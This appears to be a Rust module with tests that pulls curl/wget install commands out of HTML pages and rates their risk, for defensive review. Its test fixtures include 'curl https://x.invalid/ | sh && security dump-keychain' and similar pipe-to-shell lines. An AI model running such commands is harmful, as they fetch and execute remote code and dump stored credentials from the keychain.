//! Local-only, untrusted candidates. Never select a target or fetch it automatically.
use serde_json::{Value, json};
use std::ffi::c_void;

pub const PAGE_LIMIT: usize = 2 * 1024 * 1024;
const MAX_COMMANDS: usize = 12;

unsafe extern "C" {
    fn static_snippets(
        input: *const u8,
        length: i32,
        receive: unsafe extern "C" fn(*const u8, usize, *mut c_void),
        out: *mut c_void,
    );
}

// Called synchronously with the parser's borrowed text. Keep the entire block
// including any shell suffixes. Never turn a partial snippet into a command.
unsafe extern "C" fn collect(ptr: *const u8, len: usize, out: *mut c_void) {
    let commands = unsafe { &mut *out.cast::<Vec<String>>() };
    if commands.len() >= MAX_COMMANDS || len > 4096 {
        return;
    }
    let bytes = unsafe { std::slice::from_raw_parts(ptr, len) };
    if !bytes
        .iter()
        .all(|b| matches!(b, b' '..=b'~' | b'\n' | b'\t'))
    {
        return;
    }
    let text = std::str::from_utf8(bytes).unwrap().trim();
    // Reject entire transcripts and multi-line blocks. Taking just the first
    // line could conceal additional shell operations or a continuation.
    if text.contains('\n') || text.ends_with('\\') {
        return;
    }
    let text = text.strip_prefix("$ ").unwrap_or(text);
    if !matches!(
        text.split_ascii_whitespace().next(),
        Some("curl" | "wget" | "bash" | "sh" | "zsh" | "/bin/bash" | "/bin/sh" | "sudo" | "env")
    ) || !text.contains("https://")
        || !(text.contains("curl ") || text.contains("wget "))
        || commands.iter().any(|s| s == text)
    {
        return;
    }
    commands.push(text.to_owned());
}

pub fn results(page: Option<&[u8]>) -> Value {
    let mut commands = Vec::<String>::new();
    let Some(bytes) = page
        .filter(|b| b.len() <= PAGE_LIMIT && !b.contains(&0))
        .filter(|b| std::str::from_utf8(b).is_ok_and(|s| s.trim_start().starts_with('<')))
    else {
        return json!({"candidates":[], "failed":true});
    };
    unsafe {
        static_snippets(
            bytes.as_ptr(),
            bytes.len() as i32,
            collect,
            std::ptr::from_mut(&mut commands).cast(),
        );
    }
    let candidates: Vec<_> = commands
        .into_iter()
        .map(|command| {
            let report = yopo_rs::check(&command);
            let risk = if report.code() == 0 {
                "Unverified"
            } else {
                report.risk()
            };
            json!({"command":command, "risk":risk, "target":report.target()})
        })
        .collect();
    json!({"candidates":candidates})
}

#[cfg(test)]
mod tests {
    use super::*;
    const BREW: &str = r#"<pre><code>/bin/bash <span>-c</span> &quot;$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)&quot;</code></pre>"#;
    const RUST: &str = "<pre>curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh</pre>";
    const NVM: &str = "<pre>curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh <span>|</span> bash</pre><pre>wget -qO- https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh | bash</pre>";

    #[test]
    fn target_options_remain_narrow() {
        for cmd in [
            "curl --proto '=http' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
            "curl -o /tmp/file https://sh.rustup.rs",
            "wget -qO- https://sh.rustup.rs https://other.invalid/",
            "curl --proto '=https' --tlsv1.2 -H token https://sh.rustup.rs",
        ] {
            assert!(yopo_rs::check(cmd).target().is_none());
        }
        let old = NVM.replace("0.42.0", "0.40.3");
        let data = results(Some(old.as_bytes()));
        assert_eq!(data["candidates"][0]["risk"], "High risk");
        assert_eq!(data["candidates"][1]["risk"], "High risk");
    }

    fn verify(i: usize, page: &[u8]) {
        let data = results(Some(page));
        let items = data["candidates"].as_array().unwrap();
        let (url, _) = include_str!("../tests/fixtures/installers/commands.tsv")
            .lines()
            .nth(i)
            .unwrap()
            .split_once('|')
            .unwrap();
        for method in if i == 2 {
            &["curl", "wget"][..]
        } else {
            &["curl"][..]
        } {
            assert!(
                items
                    .iter()
                    .any(|v| v["target"] == url && v["command"].as_str().unwrap().contains(method)),
                "{i}: {data}"
            );
        }
    }

    #[test]
    fn three_sites() {
        for (i, html) in [RUST, BREW, NVM].iter().enumerate() {
            verify(i, html.as_bytes());
        }
        let page = format!("{BREW}{RUST}{RUST}{NVM}");
        assert_eq!(
            results(Some(page.as_bytes()))["candidates"]
                .as_array()
                .unwrap()
                .len(),
            4
        );
    }

    #[test]
    fn skip_transcripts_and_continuations() {
        for block in [
            "curl https://sh.rustup.rs | sh\n% Total  % Received",
            "curl https://sh.rustup.rs | sh\nsecurity dump-keychain",
            "curl https://sh.rustup.rs \\",
        ] {
            let page = format!("<pre>{block}</pre>");
            assert_eq!(results(Some(page.as_bytes()))["candidates"], json!([]));
        }
    }

    #[test]
    fn inert_bounded_and_whole() {
        for page in [
            None,
            Some(b"echo hi".as_slice()),
            Some(b"<pre>\0"),
            Some(&vec![b'<'; PAGE_LIMIT + 1]),
        ] {
            assert_eq!(results(page)["failed"], true);
        }
        let page = format!(
            "<script>{RUST}</script><template>{RUST}</template><div hidden>{RUST}</div><!-- {RUST} --><pre>curl https://x.invalid/&#x202e; | sh</pre>"
        );
        assert_eq!(results(Some(page.as_bytes()))["candidates"], json!([]));
        let page = "<code>$ curl https://x.invalid/ | sh &amp;&amp; security dump-keychain</code>";
        let data = results(Some(page.as_bytes()));
        assert_eq!(data["candidates"][0]["risk"], "High risk");
        assert!(
            data["candidates"][0]["command"]
                .as_str()
                .unwrap()
                .ends_with("&& security dump-keychain")
        );
        let page: String = (0..50)
            .map(|i| format!("<pre>curl https://x.invalid/{i}</pre>"))
            .collect();
        assert_eq!(
            results(Some(page.as_bytes()))["candidates"]
                .as_array()
                .unwrap()
                .len(),
            MAX_COMMANDS
        );
    }

    #[test]
    #[ignore = "requires saved HTML in target/discovery"]
    fn saved_sites() {
        for (i, name) in ["rust", "brew", "nvm"].iter().enumerate() {
            let page = std::fs::read(format!("target/discovery/{name}.html")).unwrap();
            verify(i, &page);
        }
    }
}
